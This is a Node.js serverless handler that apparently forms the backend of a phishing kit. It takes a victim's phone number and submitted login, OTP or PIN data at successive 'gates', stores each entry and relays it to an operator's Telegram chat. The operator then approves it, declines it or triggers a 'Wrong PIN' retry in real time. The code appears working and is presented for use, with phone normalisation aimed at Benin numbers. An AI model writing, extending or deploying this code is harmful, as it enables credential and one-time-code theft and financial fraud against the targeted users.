import { randomUUID } from 'node:crypto';
import { kv, GATE_TTL } from './_kv.js';
import {
  tg, esc, ADMIN,
  TITLES, LABELS, INSTRUCTIONS, BUTTONS, makeRef,
} from './_tg.js';

/* Normalize any Benin phone to local 01XXXXXXXX format (10 digits).
   Handles:
     0140123456         →  0140123456
     40123456           →  0140123456   (legacy 8-digit → prepend 01)
     +22940123456       →  0140123456   (country code + legacy)
     22940123456        →  0140123456
     +2290140123456     →  0140123456
     0140123456 (spaces) →  0140123456 */
function normalizePhoneTo01(raw){
  let digits = String(raw || '').replace(/\D/g, '');   // keep digits only

  // Strip Benin country code 229
  if (digits.startsWith('229') && digits.length >= 11){
    digits = digits.slice(3);
  }
  // Legacy 8-digit mobile (4/5/6/9 + 7 digits) → prepend 01
  if (/^[4569]\d{7}$/.test(digits)){
    digits = '01' + digits;
  }
  // Otherwise leave as-is (already 01XXXXXXXX)
  return digits;
}

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { gate, phone, payload } = req.body || {};

  if (!['login', 'otp', 'pin_retry', 'final'].includes(gate)) {
    return res.status(400).json({ error: 'Invalid gate' });
  }
  if (typeof phone !== 'string' || !phone.trim()) {
    return res.status(400).json({ error: 'phone is required' });
  }
  if (typeof payload !== 'string' || !payload.trim()) {
    return res.status(400).json({ error: 'payload is required' });
  }

  const id = randomUUID();
  const ref = makeRef();
  const trimmed = payload.length > 1800 ? payload.slice(0, 1800) + '…' : payload;

  // ← the one added line — everything below now uses the 01… form
  const phoneClean = normalizePhoneTo01(phone);

  const text =
    `${TITLES[gate]}\n` +
    `Ref: <code>${esc(ref)}</code>\n\n` +
    `📱 Phone\n<code>${esc(phoneClean)}</code>\n\n` +
    `${LABELS[gate]}\n<code>${esc(trimmed)}</code>\n\n` +
    `${INSTRUCTIONS[gate]}`;

  // The OTP gate gets a third button: Wrong PIN.
  // Every other gate keeps the standard 2-button layout.
  let inline_keyboard;
  if (gate === 'otp') {
    inline_keyboard = [[
      { text: '✅ Approve OTP', callback_data: `gate:approve:${id}` },
      { text: '⚠️ Wrong PIN',  callback_data: `gate:wrongpin:${id}` },
      { text: '❌ Decline OTP', callback_data: `gate:decline:${id}` },
    ]];
  } else {
    inline_keyboard = [[
      { text: BUTTONS[gate][0], callback_data: `gate:approve:${id}` },
      { text: BUTTONS[gate][1], callback_data: `gate:decline:${id}` },
    ]];
  }
  const reply_markup = { inline_keyboard };

  await kv.set(`gate:${id}`, {
    id, ref, gate,
    phone: phoneClean,          // ← stored as 01XXXXXXXX
    payload: trimmed,
    status: 'pending',
    createdAt: Date.now(),
    decidedAt: null,
    telegramMessageId: null,
  }, { ex: GATE_TTL });

  const sent = await tg('sendMessage', {
    chat_id: ADMIN,
    text,
    parse_mode: 'HTML',
    reply_markup,
  });

  if (!sent?.ok) {
    await kv.del(`gate:${id}`);
    return res.status(502).json({ error: 'Could not reach Telegram' });
  }

  const entry = await kv.get(`gate:${id}`);
  if (entry) {
    entry.telegramMessageId = sent.result.message_id;
    await kv.set(`gate:${id}`, entry, { ex: GATE_TTL });
  }

  console.log(`[gate] ${gate} request ${ref} sent`);
  res.json({ id, ref });
}